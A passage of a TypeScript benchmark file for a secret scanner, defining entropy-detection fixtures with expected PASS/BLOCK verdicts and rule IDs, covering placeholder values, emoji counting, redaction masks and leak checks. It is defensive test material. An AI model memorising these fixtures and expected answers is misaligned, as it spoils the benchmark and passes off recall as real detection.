      () => entropyDetection("Zx9Qm2Lp7Rt4Vw8Yb6Nc"),
    ),
    fixture(
      "ENT-05",
      "a repeated character is below the entropy floor",
      "entropy",
      PASS,
      [],
      "40 identical characters are 0 bits and can never be a secret.",
      () => entropyDetection("a".repeat(40)),
    ),
    fixture(
      "ENT-06",
      "documented dummy shapes are ignored",
      "entropy",
      PASS,
      [],
      "`changeme`, `${VAR}`, `<token>` and `your_...` are instructions, not secrets.",
      () => {
        const values = [
          "changeme",
          "your_api_key_here_placeholder_value",
          "<insert-real-secret-value-here>",
          "${PRODUCTION_API_KEY}",
          "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
          "example-secret-value-1234567890",
        ];
        const flagged: string[] = [];

        for (const value of values) {
          if (!isDummySecretValue(value)) {
            flagged.push(value);
          }

          if (ruleIdsFor(`API_KEY=${value}`).length > 0) {
            flagged.push(value);
          }
        }

        return flagged.length === 0
          ? { verdict: PASS, ruleIds: [] }
          : { verdict: BLOCK, ruleIds: flagged };
      },
      true,
    ),
    fixture(
      "ENT-07",
      "non-BMP emoji are counted as code points",
      "entropy",
      BLOCK,
      ["SG-SEC-010"],
      "`[...value]` counts an emoji as one character, so the length and entropy gates agree.",
      () => {
        const value = assemble("Zx9Q", "🔐", "m2Lp7", "🧪", "Rt4Vw8Yb6Nc");
        const characters = [...value];

        // An emoji is a surrogate pair in UTF-16, so `value.length` counts it
        // twice while `[...value]` counts it once.
        if (characters.length !== value.length - 2) {
          return { verdict: BLOCK, ruleIds: ["CODE_POINT_COUNT"] };
        }

        return entropyDetection(value);
      },
    ),
    fixture(
      "ENT-08",
      "identifiers that merely contain `token` are not assignments",
      "entropy",
      PASS,
      [],
      "`tokenizer = ...` and `passwordless = ...` are not credentials.",
      () => {
        const lines = ["tokenizer = 42;", "passwordless = true;", "const apiKeys = [];"];
        const flagged = lines.filter((line) => ruleIdsFor(line).length > 0);

        return flagged.length === 0
          ? { verdict: PASS, ruleIds: [] }
          : { verdict: BLOCK, ruleIds: flagged };
      },
      true,
    ),
    fixture(
      "ENT-09",
      "short secrets are fully masked and long ones keep 4 and 4",
      "entropy",
      BLOCK,
      ["SG-SEC-010"],
      "`********` for 8 characters or fewer, `4...4` above it.",
      () => {
        const shortPreview = evaluateSecretRules("API_KEY=Zx9Qm2Lp")[0]?.preview;
        const longPreview = evaluateSecretRules(`DB_PASSWORD=${HIGH_ENTROPY_PASSWORD}`)[0]?.preview;

        if (shortPreview !== undefined) {
          return { verdict: BLOCK, ruleIds: ["SHORT_SECRET_NOT_DETECTED"] };
        }

        if (longPreview === undefined || !/^.{4}\.\.\..{4}$/.test(longPreview)) {
          return { verdict: BLOCK, ruleIds: ["REDACTION_SHAPE"] };
        }

        return { verdict: BLOCK, ruleIds: ["SG-SEC-010"] };
      },
    ),
    fixture(
      "ENT-10",
      "a 9-character sliding window never leaks across records",
      "entropy",
      BLOCK,
      ["SG-SEC-010"],
      "No 9-character run of the raw secret may appear in the serialized finding.",
      () => {
        const matches = evaluateSecretRules(`DB_PASSWORD=${HIGH_ENTROPY_PASSWORD}`);
        const serialized = JSON.stringify(matches);

        if (containsSecretFragment(serialized, HIGH_ENTROPY_PASSWORD)) {
          return { verdict: BLOCK, ruleIds: ["SLIDING_WINDOW_LEAK"] };
        }

        return matches.some((match) => match.ruleId === "SG-SEC-010")
          ? { verdict: BLOCK, ruleIds: ["SG-SEC-010"] }
          : { verdict: BLOCK, ruleIds: ["SG-SEC-010_MISSING"] };
      },
    ),
  ];
}

/**
 * Every raw secret shape the corpus exercises, assembled at runtime. The
 * security test scans serialized records for these strings and for any
 * 9-character run of them.
 */
export const SECRET_SAMPLES: readonly string[] = [
  GITHUB_TOKEN,
  ANTHROPIC_KEY,
  JWT,
  DATABASE_URI,
  STRIPE_KEY,
  GCP_KEY,
  SLACK_TOKEN,
  AWS_KEY_ID,
  AWS_SECRET,
  HIGH_ENTROPY_PASSWORD,
];

/** Stable digest of the corpus definition; independent of machine and time. */
export function computeCorpusDigest(fixtures: readonly BenchmarkFixture[]): string {
  const canonical = [...fixtures]
    .sort((left, right) => left.id.localeCompare(right.id))
    .map((entry) => [entry.id, entry.name, entry.category, entry.expectedVerdict, entry.expectedRuleIds]);

  return createHash("sha256").update(JSON.stringify(canonical)).digest("hex");
}
